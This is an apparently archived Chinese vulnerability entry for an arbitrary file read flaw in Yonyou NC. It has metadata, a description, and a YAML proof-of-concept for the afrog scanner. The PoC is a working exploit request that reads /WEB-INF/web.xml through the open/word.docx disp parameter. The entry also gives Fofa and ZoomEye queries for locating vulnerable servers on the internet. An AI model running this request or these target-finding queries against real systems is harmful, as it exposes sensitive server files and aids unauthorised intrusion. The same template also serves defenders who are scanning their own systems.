---
title: 'yonyou-nc-word-docx-fileread: 用友NC word.docx存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友NC word docx
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-word-docx-fileread.yaml
biupoc_url: https://poc.biu.life/ti/Rj32w4Yc1gmccsFcFmlhTvmwp9VNAi_ijA_gG7cQRgv10ukmpCbz1p-wWHZCaBuXkQXSss5qBJnycTPwfpAYYcf5SJRGLelQ8FrnFxTVLNzVwjsxWx4Q-_iEwTEzGtLYlLAmpu4
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4339
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00692
- https://www.cnblogs.com/limanman233/p/18489683
- https://cn-sec.com/archives/2240414.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/AboSteam/POPC/blob/main/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
---

# yonyou-nc-word-docx-fileread: 用友NC word.docx存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Rj32w4Yc1gmccsFcFmlhTvmwp9VNAi_ijA_gG7cQRgv10ukmpCbz1p-wWHZCaBuXkQXSss5qBJnycTPwfpAYYcf5SJRGLelQ8FrnFxTVLNzVwjsxWx4Q-_iEwTEzGtLYlLAmpu4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友NC word docx
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 NC 前台存在open/word.docx文件读取漏洞，攻击者尝试拼接恶意请求实现任意文件读取，从而获取敏感文件路径信息。Fofa: body="UClient.dmg"ZoomEye: app:"Yonyou NC httpd"

## PoC

```yaml
id: yonyou-nc-word-docx-fileread

info:
  name: 用友NC word.docx存在任意文件读取漏洞
  author: Y3y1ng
  severity: high
  verified: true
  description: |-
    用友 NC 前台存在open/word.docx文件读取漏洞，攻击者尝试拼接恶意请求实现任意文件读取，从而获取敏感文件路径信息。
    Fofa: body="UClient.dmg"
    ZoomEye: app:"Yonyou NC httpd"
  reference:
    - https://mp.weixin.qq.com/s/RKAwMJoUivdzuQ6umuPKWw
  tags: yonyou,fileread
  created: 2023/12/04

rules:
  r0:
    request:
      method: GET
      path: /portal/docctr/open/word.docx?disp=/WEB-INF/web.xml
    expression: |
      response.status == 200 &&
      response.body.bcontains(b"<?xml") &&
      response.body.bcontains(b"encoding") &&
      response.body.bcontains(b"NC Portal")
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nc-word-docx-fileread-用友nc-word-docx存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_yonyou-nc-word-docx-fileread-用友nc-word-docx存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-word-docx-fileread.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4339
- https://www.cnvd.org.cn/flaw/show/CNVD-2025-00692
- https://www.cnblogs.com/limanman233/p/18489683
- https://cn-sec.com/archives/2240414.html
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/AboSteam/POPC/blob/main/%E7%94%A8%E5%8F%8BNC%20word.docx%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
